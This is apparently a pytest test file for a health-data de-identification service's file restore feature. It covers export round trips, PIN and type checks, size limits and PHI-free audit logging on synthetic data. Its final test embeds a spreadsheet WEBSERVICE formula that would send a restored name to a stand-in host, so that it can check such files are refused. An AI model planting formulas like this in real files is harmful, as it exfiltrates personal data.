"""Downloads in the upload's own type and Restore names in a file, through the engine service
(contract 0.4.0, decision D-33). Each file is checked, downloaded in its own type, given back to
/restore/file and read again: the tokenized values come back; dates and ages were generalized and
stay so. Synthetic data only."""

import io
import json
import re
import zipfile

import pytest
from PIL import Image

from app.engine.main import default_registry
from documents import DocxAdapter, PageDownloadWriter, XlsxAdapter, ocr
from tests.fixtures.synthetic import generate

from .conftest import PIN

needs_ocr = pytest.mark.skipif(not ocr.available(), reason="Tesseract is not installed")
RESTORED = re.compile(r'attachment; filename="restored_\d{4}-\d{2}-\d{2}_\d{4}\.(\w+)"')
GENERALIZED = ("DATE", "AGE", "ZIP")


@pytest.fixture()
def client(make_client):
    return make_client(registry=default_registry())


def approved(client, fixture):
    job = client.post("/v1/jobs", files={"file": (fixture.name, fixture.data, "application/octet-stream")}).json()
    jid = job["job_id"]
    for u in client.get(f"/v1/jobs/{jid}/view").json()["units"]:
        for h in u["highlights_original"]:
            if h["status"] == "review":
                client.post(f"/v1/jobs/{jid}/findings/{h['finding_id']}", json={"action": "remove"})
    assert client.post(f"/v1/jobs/{jid}/approve", json={"attestation": True}).status_code == 200
    return jid, job["export_formats"]


def text_of(data: bytes, ext: str) -> str:
    if ext in ("pdf", "png", "jpg", "tiff"):
        return PageDownloadWriter().read_back(data, ext).decode()
    if ext == "docx":
        return "\n".join(u.text for u in DocxAdapter().read(data, "x").units)
    if ext == "xlsx":
        return "\n".join(u.text for u in XlsxAdapter().read(data, "x").units)
    return data.decode("utf-8-sig")


def restore(client, name, data, pin=PIN):
    return client.post("/v1/restore/file", files={"file": (name, data, "application/octet-stream")},
                       data={} if pin is None else {"pin": pin})


ROUND_TRIPS = [
    (generate.txt_note, "txt"), (generate.md_note, "md"), (generate.csv_table, "csv"),
    (generate.docx_note, "docx"), (generate.xlsx_table, "xlsx"), (generate.json_record, "json"),
    pytest.param(generate.docx_with_picture, "docx", marks=needs_ocr),       # its picture's words are read with OCR
]
PAGE_TRIPS = [(generate.pdf_note, "pdf"), (generate.pdf_scan, "pdf"), (generate.png_scan, "png"),
              (generate.jpg_photo_of_note, "jpg")]


def _round_trip(client, make, own):
    fixture = make()
    jid, formats = approved(client, fixture)
    assert formats[0] == own                                     # the upload's own type first
    out = client.post(f"/v1/jobs/{jid}/export", json={"format": own})
    assert out.status_code == 200, out.text
    assert out.headers["content-disposition"].endswith(f'.{own}"')
    shared = text_of(out.content, own)
    assert not [g["value"] for g in fixture.gold if g["value"].lower() in shared.lower()]
    back = restore(client, f"answer.{own}", out.content)
    assert back.status_code == 200, back.text
    assert back.headers["cache-control"] == "no-store"
    assert RESTORED.fullmatch(back.headers["content-disposition"]).group(1) == own
    assert int(back.headers["x-restored-count"]) >= 1
    if own not in ("pdf", "png", "jpg", "tiff"):
        assert int(back.headers["x-unknown-count"]) == 0
    return fixture, text_of(back.content, own)


@pytest.mark.parametrize("make, own", ROUND_TRIPS)
def test_d33_every_file_downloads_in_its_own_type_and_its_names_restore_in_that_type(client, make, own):
    fixture, restored = _round_trip(client, make, own)
    tokenized = [g["value"] for g in fixture.gold if not g["hidden"] and g["category"] not in GENERALIZED]
    assert tokenized and not [v for v in tokenized if v not in restored]


@needs_ocr
@pytest.mark.parametrize("make, own", PAGE_TRIPS, ids=[own + ":" + make.__name__ for make, own in PAGE_TRIPS])
def test_d33_page_downloads_restore_on_their_pages(client, make, own):
    fixture, restored = _round_trip(client, make, own)
    tokenized = [g["value"] for g in fixture.gold if not g["hidden"] and g["category"] not in GENERALIZED]
    found = [v for v in tokenized if v.lower() in restored.lower()]
    # Read back with OCR from the small labels of a page download: a code read wrongly is left as
    # it is (and counted), never guessed, so a few may stay coded.
    assert len(found) * 2 >= len(tokenized) and found


def test_d33_markdown_and_pictures_are_offered_in_their_own_type(client):
    md = client.post("/v1/jobs", files={"file": ("note.md", generate.md_note().data)}).json()
    assert md["export_formats"] == ["md", "txt"]
    assert approved(client, generate.json_record())[1] == ["json", "md", "txt"]
    assert approved(client, generate.docx_note())[1] == ["docx", "md", "txt"]


@needs_ocr
def test_d33_a_picture_with_several_pages_is_offered_as_tiff_and_pdf_only(client):
    frames = [Image.open(io.BytesIO(generate.png_scan().data)).convert("RGB") for _ in range(2)]
    buffer = io.BytesIO()
    frames[0].save(buffer, format="TIFF", save_all=True, append_images=frames[1:])
    job = client.post("/v1/jobs", files={"file": ("two_pages.tiff", buffer.getvalue())}).json()
    assert job["export_formats"] == ["tiff", "pdf", "md", "txt"]


def test_d33_restore_file_needs_the_pin_and_a_known_type(client, vault):
    token = vault.token_for("PATIENT", "Maria Gonzalez", "doc")
    data = f"Answer for {token}.".encode()
    assert restore(client, "answer.txt", data, pin=None).json()["code"] == "pin_required"
    assert restore(client, "answer.txt", data, pin="0000").json()["code"] == "pin_required"
    assert restore(client, "answer.exe", data).json()["code"] == "restore_type"
    assert restore(client, "answer", data).json()["code"] == "restore_type"
    assert restore(client, "answer.docx", b"not a package").json()["code"] == "restore_unreadable"
    assert restore(client, "answer.json", b'{"a": ').status_code == 200          # not JSON: replaced as text
    ok = restore(client, "answer.txt", data)
    assert ok.content == b"Answer for Maria Gonzalez." and ok.headers["x-restored-count"] == "1"
    assert ok.headers["content-type"].startswith("text/plain")


def test_d33_restore_file_without_text_recognition_says_so(client, vault, monkeypatch):
    monkeypatch.setattr(ocr, "available", lambda: False)
    assert restore(client, "scan.png", generate.png_scan().data).json()["code"] == "needs_ocr"


def test_d33_restore_file_is_size_limited(make_client):
    small = make_client(registry=default_registry(), max_upload_bytes=1024)
    assert restore(small, "answer.txt", b"x" * 4096).json()["code"] == "file_too_large"


def test_d33_sec3_restore_file_writes_a_phi_free_audit_event(client, vault, capsys):
    token = vault.token_for("PATIENT", "Maria Gonzalez", "doc")
    restore(client, "Maria_Gonzalez_answer.docx", _docx_with(token))
    restore(client, "answer.txt", token.encode(), pin="0000")
    records = [json.loads(line) for line in capsys.readouterr().out.splitlines() if line.startswith("{")]
    assert [(r["event"], r["outcome"], r.get("file_type")) for r in records] == [
        ("restore", "ok", "docx"), ("restore", "denied", "txt")]
    fields = json.dumps([{k: v for k, v in r.items() if k not in ("request_id", "ts")} for r in records])
    for raw in ("Maria", "Gonzalez", token, PIN, "answer"):
        assert raw not in fields


def _docx_with(text: str) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as package:
        package.writestr("[Content_Types].xml", "<Types/>")
        package.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/'
                                              f'wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>{text}</w:t>'
                                              "</w:r></w:p></w:body></w:document>")
    return out.getvalue()


def test_d40_stored_detail_with_a_line_break_is_written_on_one_line():
    # A detail found across a line break in a PDF ("Example\nTwo Lines") is stored with its break.
    # Writing it over its code on a page picture must not fail the whole restore (found on Windows).
    from PIL import Image

    from documents.restore import _write_value
    page = Image.new("RGB", (400, 60), (255, 255, 255))
    _write_value(page, (10, 20, 120, 36), "Example\nTwo  Lines\t2026", 390)
    assert page.getbbox() is not None and any(px != (255, 255, 255) for px in page.getdata())


def test_invariant_1_a_file_that_fetches_something_is_refused_with_the_way_on(client, vault):
    """D-77: with the name in the address of what it fetches, such a file would send it out."""
    token = vault.token_for("PATIENT", "Maria Gonzalez", "doc")
    data = f'name,x\n{token},"=WEBSERVICE(""http://a.example/?n=""&A2)"\n'.encode()
    answer = restore(client, "answer.csv", data)
    assert (answer.status_code, answer.json()["code"]) == (422, "restore_fetches") and "Gonzalez" not in answer.text
    assert "paste it into Restore names" in answer.json()["message"]
